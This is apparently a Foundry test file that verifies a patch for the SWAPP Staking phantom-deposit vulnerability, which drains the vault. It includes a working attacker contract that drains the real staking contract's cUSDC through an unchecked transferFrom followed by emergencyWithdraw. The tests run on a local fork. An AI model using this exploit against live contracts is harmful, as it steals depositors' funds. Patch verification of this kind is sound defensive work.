// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the SWAPP Staking (July 2025) phantom-deposit drain.
//
// The fix (patch/fix.diff): deposit()'s non-stablecoin branch pulls the tokens with
// SafeERC20.safeTransferFrom instead of a bare transferFrom whose bool return was
// ignored. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/Staking.sol) compiled with the on-chain contract's exact compiler settings
// (solc 0.7.6, optimizer 200 runs); it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-07-SWAPPStaking_exp --match-path test/SWAPPStaking_patch.sol -vv

interface ICErc20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
    function transfer(address dst, uint256 amount) external returns (bool);
}

interface IStaking {
    function balanceOf(address user, address token) external view returns (uint256);
    function deposit(address tokenAddress, uint256 amount, address referrer) external;
    function withdraw(address tokenAddress, uint256 amount) external;
    function emergencyWithdraw(address tokenAddress) external;
    function epochIsInitialized(address token, uint128 epochId) external view returns (bool);
    function getCurrentEpoch() external view returns (uint128);
    function manualEpochInit(address[] memory tokens, uint128 epochId) external;
}

IStaking constant STAKING = IStaking(0x245a551ee0F55005e510B239c917fA34b41B3461);
ICErc20 constant CUSDC = ICErc20(0x39AA39c021dfbaE8faC545936693aC917d5E7563);

function initEpochs(address token) {
    address[] memory tokens = new address[](1);
    tokens[0] = token;
    uint128 currentEpoch = STAKING.getCurrentEpoch();
    for (uint128 i = 0; i < currentEpoch; i++) {
        STAKING.manualEpochInit(tokens, i);
    }
}

/// The DeFiHackLabs attack from test/SWAPPStaking_exp.sol (exploit()), moved into its own
/// contract so it can run against both versions.
contract SWAPPStakingAttacker {
    function run() external {
        initEpochs(address(CUSDC));
        CUSDC.approve(address(STAKING), type(uint256).max);
        uint256 stakingBalance = CUSDC.balanceOf(address(STAKING));
        STAKING.deposit(address(CUSDC), stakingBalance, address(0));
        STAKING.emergencyWithdraw(address(CUSDC));
        CUSDC.transfer(address(this), stakingBalance); // no-op self-transfer, as in the PoC
    }
}

/// A plain ERC20 that reverts on failure, standing in for an honest non-stablecoin
/// staking token (the deposit branch the fix changes).
contract MockToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract SWAPPStakingPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x245a551ee0f55005e510b239c917fa34b41b3461.hex";
    uint256 constant FORK_BLOCK = 22_957_532;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", FORK_BLOCK);
        vm.label(address(STAKING), "Staking");
        vm.label(address(CUSDC), "cUSDC");
    }

    function _applyPatch() internal {
        vm.etch(address(STAKING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attacker walks off with the vault's whole cUSDC balance.
    function test_vulnerable_exploitDrainsVault() public {
        uint256 vaultBefore = CUSDC.balanceOf(address(STAKING));
        SWAPPStakingAttacker attacker = new SWAPPStakingAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: vault cUSDC before", vaultBefore, 8);
        emit log_named_decimal_uint("vulnerable: attacker cUSDC after", CUSDC.balanceOf(address(attacker)), 8);
        emit log_named_decimal_uint("vulnerable: vault cUSDC after", CUSDC.balanceOf(address(STAKING)), 8);
        assertEq(CUSDC.balanceOf(address(attacker)), vaultBefore, "attacker takes the vault's cUSDC");
        assertEq(CUSDC.balanceOf(address(STAKING)), 0, "vault drained");
    }

    /// The patched contract: the phantom deposit reverts, nothing is credited, nothing leaves the vault.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultBefore = CUSDC.balanceOf(address(STAKING));
        SWAPPStakingAttacker attacker = new SWAPPStakingAttacker();
        vm.expectRevert(bytes("SafeERC20: ERC20 operation did not succeed"));
        attacker.run();
        emit log_named_decimal_uint("patched: vault cUSDC before", vaultBefore, 8);
        emit log_named_decimal_uint("patched: vault cUSDC after", CUSDC.balanceOf(address(STAKING)), 8);
        emit log_named_decimal_uint("patched: attacker cUSDC after", CUSDC.balanceOf(address(attacker)), 8);
        assertEq(CUSDC.balanceOf(address(STAKING)), vaultBefore, "vault keeps its cUSDC");
        assertEq(CUSDC.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(STAKING.balanceOf(address(attacker), address(CUSDC)), 0, "no phantom staking balance");
    }

    /// The patch keeps the non-stablecoin branch working: a real deposit of a standard token is
    /// pulled and credited, and withdraw() returns it.
    function test_patched_tokenDepositAndWithdrawStillWork() public {
        _applyPatch();
        MockToken token = new MockToken();
        address alice = makeAddr("alice");
        uint256 amount = 1_000e18;
        token.mint(alice, amount);
        initEpochs(address(token));

        vm.startPrank(alice);
        token.approve(address(STAKING), amount);
        STAKING.deposit(address(token), amount, address(0));
        assertEq(token.balanceOf(address(STAKING)), amount, "tokens pulled into the vault");
        assertEq(token.balanceOf(alice), 0);
        assertEq(STAKING.balanceOf(alice, address(token)), amount, "deposit credited");

        STAKING.withdraw(address(token), amount);
        vm.stopPrank();
        assertEq(token.balanceOf(alice), amount, "withdraw returns the tokens");
        assertEq(STAKING.balanceOf(alice, address(token)), 0);
    }

    /// The patch's own guarantee: a token that returns false without moving anything can no
    /// longer be "deposited" for free.
    function test_patched_falseReturningTokenNotCredited() public {
        _applyPatch();
        address bob = makeAddr("bob");
        initEpochs(address(CUSDC));
        vm.startPrank(bob);
        CUSDC.approve(address(STAKING), type(uint256).max);
        vm.expectRevert(bytes("SafeERC20: ERC20 operation did not succeed"));
        STAKING.deposit(address(CUSDC), 1e8, address(0));
        vm.stopPrank();
        assertEq(STAKING.balanceOf(bob, address(CUSDC)), 0, "nothing credited");
    }
}
